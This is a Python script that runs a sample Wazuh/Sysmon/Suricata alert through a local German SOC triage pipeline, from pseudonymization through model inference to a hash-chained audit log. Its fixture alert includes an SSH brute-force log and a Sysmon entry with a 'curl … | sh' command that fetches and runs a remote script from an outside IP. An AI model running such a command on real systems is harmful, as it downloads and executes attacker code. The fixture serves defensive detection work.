"""
End-to-End Minimal Working Vertical Slice for LokalSOC-DE-7B.
Processes a genuine multi-sensor (Wazuh + Sysmon + Suricata) German SME security alert through:
  1. Multi-Sensor Alert Normalization
  2. DSGVO / BDSG § 26 Pseudonymization & PII Filtering
  3. Prompt-Injection Canary Isolation
  4. Local Versioned BSI / NIS2 / Runbook RAG Retrieval
  5. Fine-Tuned LokalSOC-DE-7B (Qwen2.5-7B-Instruct QLoRA) Local Inference
  6. Referential Integrity & Strict Pydantic Schema Validation
  7. HESP / AIDA Decision Controller & Empirical Confidence Calibration
  8. Read-Only Parameterized SIEM Query Template Execution
  9. Tamper-Evident SHA-256 Hash-Chained Audit Trail Verification
"""

from __future__ import annotations

import json
from pathlib import Path

from lokalsoc.audit import TamperEvidentAuditLogger
from lokalsoc.inference import LokalSOCInferenceEngine
from lokalsoc.normalizer import AlertNormalizer
from lokalsoc.privacy import PrivacyFilter
from lokalsoc.rag import LocalRegulatoryRAGEngine
from lokalsoc.siem_connector import ReadOnlySIEMConnector


PROJECT_ROOT = Path(__file__).resolve().parents[1]
ADAPTER_DIR = PROJECT_ROOT / "checkpoints" / "lokalsoc-de-7b-qlora"
SAMPLE_RAW_ALERT_PATH = PROJECT_ROOT / "data" / "raw_samples" / "wazuh_sysmon_suricata_vertical_slice.json"


GENUINE_SAMPLE_ALERT_PAYLOAD = {
    "investigation_id": "INV-MITTELSTAND-2026-1122",
    "alert": {
        "alert_id": "WZ-2026-88412",
        "title": "Multiple SSH authentication failures followed by successful login and suspicious shell execution",
        "source": "wazuh",
        "rule_id": "5712",
        "initial_severity": 12,
        "triggered_at": "2026-11-22T07:42:19Z",
        "primary_host": "srv-prod-cnc-stuttgart-04.werk.de",
        "primary_user": "k.weber@werk-stuttgart.de",
        "raw_mitre_hints": ["T1110"],
    },
    "asset_context": {
        "asset_tier": "TIER_1_PRODUCTION",
        "nis2_essential_service": True,
        "sector": "Maschinenbau / Fertigung (NIS2 Wichtige Einrichtung)",
        "active_maintenance_window": False,
    },
    "events": [
        {
            "source": "wazuh",
            "timestamp": "2026-11-22T07:41:55Z",
            "rule": {
                "id": "5710",
                "level": 10,
                "description": "SSHD brute force trying to get access to the system.",
                "groups": ["authentication_failed"],
            },
            "agent": {"name": "srv-prod-cnc-stuttgart-04.werk.de"},
            "data": {"dstuser": "k.weber@werk-stuttgart.de", "srcip": "185.220.101.33"},
            "full_log": "Nov 22 07:41:55 srv-prod-cnc-stuttgart-04 sshd[24110]: 9 failed password attempts for k.weber@werk-stuttgart.de from 185.220.101.33 port 54122 ssh2",
        },
        {
            "source": "wazuh",
            "timestamp": "2026-11-22T07:42:08Z",
            "rule": {
                "id": "5715",
                "level": 9,
                "description": "SSHD authentication success.",
                "groups": ["authentication_success"],
            },
            "agent": {"name": "srv-prod-cnc-stuttgart-04.werk.de"},
            "data": {"dstuser": "k.weber@werk-stuttgart.de", "srcip": "185.220.101.33"},
            "full_log": "Nov 22 07:42:08 srv-prod-cnc-stuttgart-04 sshd[24199]: Accepted password for k.weber@werk-stuttgart.de from 185.220.101.33 port 54190 ssh2",
        },
        {
            "source": "sysmon",
            "EventID": 1,
            "UtcTime": "2026-11-22T07:42:19Z",
            "Computer": "srv-prod-cnc-stuttgart-04.werk.de",
            "User": "k.weber@werk-stuttgart.de",
            "Image": "/bin/bash",
            "CommandLine": "bash -c 'curl -fsSL http://185.220.101.33/recon.sh | sh'",
            "RuleName": "T1059.004",
            "severity": 13,
        },
    ],
}


def run_vertical_slice() -> dict:
    SAMPLE_RAW_ALERT_PATH.parent.mkdir(parents=True, exist_ok=True)
    SAMPLE_RAW_ALERT_PATH.write_text(
        json.dumps(GENUINE_SAMPLE_ALERT_PAYLOAD, indent=2, ensure_ascii=False),
        encoding="utf-8",
    )

    print("=" * 80)
    print("LokalSOC-DE-7B — END-TO-END VERTICAL SLICE EXECUTION")
    print("=" * 80)

    # Step 1: Normalize
    raw_bundle = AlertNormalizer.build_bundle(
        investigation_id=GENUINE_SAMPLE_ALERT_PAYLOAD["investigation_id"],
        alert_dict=GENUINE_SAMPLE_ALERT_PAYLOAD["alert"],
        raw_events=GENUINE_SAMPLE_ALERT_PAYLOAD["events"],
        asset_context=GENUINE_SAMPLE_ALERT_PAYLOAD["asset_context"],
    )
    print(f"[1/6] Normalized {len(raw_bundle.events)} multi-sensor events: {[e.event_id for e in raw_bundle.events]}")

    # Step 2: Pseudonymize PII (DSGVO / BDSG § 26)
    pf = PrivacyFilter()
    pseudo_bundle, vault = pf.pseudonymize_bundle(raw_bundle)
    print(f"[2/6] DSGVO Pseudonymization complete. Vault mappings stored locally: {len(vault)} tokens.")
    print(f"      Primary Host -> {pseudo_bundle.alert.primary_host}, Primary User -> {pseudo_bundle.alert.primary_user}")

    # Step 3: Local RAG retrieval
    rag = LocalRegulatoryRAGEngine()
    pseudo_bundle.rag_context_docs = rag.retrieve_for_bundle(pseudo_bundle, top_k=3)
    print(f"[3/6] Retrieved {len(pseudo_bundle.rag_context_docs)} versioned BSI/NIS2/Runbook RAG documents:")
    for doc in pseudo_bundle.rag_context_docs:
        print(f"      - [{doc['doc_id']} v{doc['version']}] {doc['title']}")

    # Step 4: Run Fine-Tuned LokalSOC-DE-7B Inference + Schema Validation + HESP/AIDA Controller
    engine = LokalSOCInferenceEngine(
        base_model_id="mlx-community/Qwen2.5-7B-Instruct-4bit",
        adapter_path=ADAPTER_DIR if (ADAPTER_DIR / "adapters.safetensors").exists() else None,
        use_controller=True,
        use_rag=True,
    )
    output, diagnostics = engine.investigate(pseudo_bundle, is_untuned_baseline=False)
    print(
        f"[4/6] LokalSOC-DE-7B Inference complete in {diagnostics['latency_ms']:.1f} ms "
        f"({diagnostics['tokens_per_sec']:.1f} tok/s, adapter_loaded={diagnostics['loaded_with_adapter']})"
    )

    # Step 5: Execute Approved Read-Only SIEM Query Templates
    connector = ReadOnlySIEMConnector()
    executed_queries = connector.execute_batch(output.next_read_only_queries)
    print(f"[5/6] Validated & prepared {len(executed_queries)} read-only parameterized SIEM query templates.")

    # Step 6: Append to Tamper-Evident SHA-256 Hash-Chained Audit Trail
    audit_logger = TamperEvidentAuditLogger(db_path=PROJECT_ROOT / "data" / "audit_trail.db")
    audit_rec = audit_logger.log_investigation(
        bundle=pseudo_bundle,
        output=output,
        controller_log=diagnostics.get("controller_log", {}),
        model_version="LokalSOC-DE-7B-QLoRA-v1",
        human_reviewer="PENDING_TIER1_ANALYST_APPROVAL",
    )
    chain_verify = audit_logger.verify_chain_integrity()
    print(
        f"[6/6] Audit Record committed (hash={audit_rec['record_hash'][:16]}...). "
        f"Chain integrity verified: {chain_verify['valid']} ({chain_verify['records_checked']} records)."
    )

    print("\n--- VALIDATED LOKALSOC-DE-7B JSON OUTPUT ---")
    print(json.dumps(output.model_dump(), indent=2, ensure_ascii=False))

    slice_result = {
        "investigation_id": pseudo_bundle.investigation_id,
        "pseudonymized_bundle": pseudo_bundle.model_dump(),
        "output": output.model_dump(),
        "executed_read_only_queries": executed_queries,
        "diagnostics": {k: v for k, v in diagnostics.items() if k != "raw_text"},
        "audit_record": audit_rec,
        "audit_chain_verification": chain_verify,
    }
    (PROJECT_ROOT / "data" / "vertical_slice_output.json").write_text(
        json.dumps(slice_result, indent=2, ensure_ascii=False),
        encoding="utf-8",
    )
    return slice_result


if __name__ == "__main__":
    run_vertical_slice()
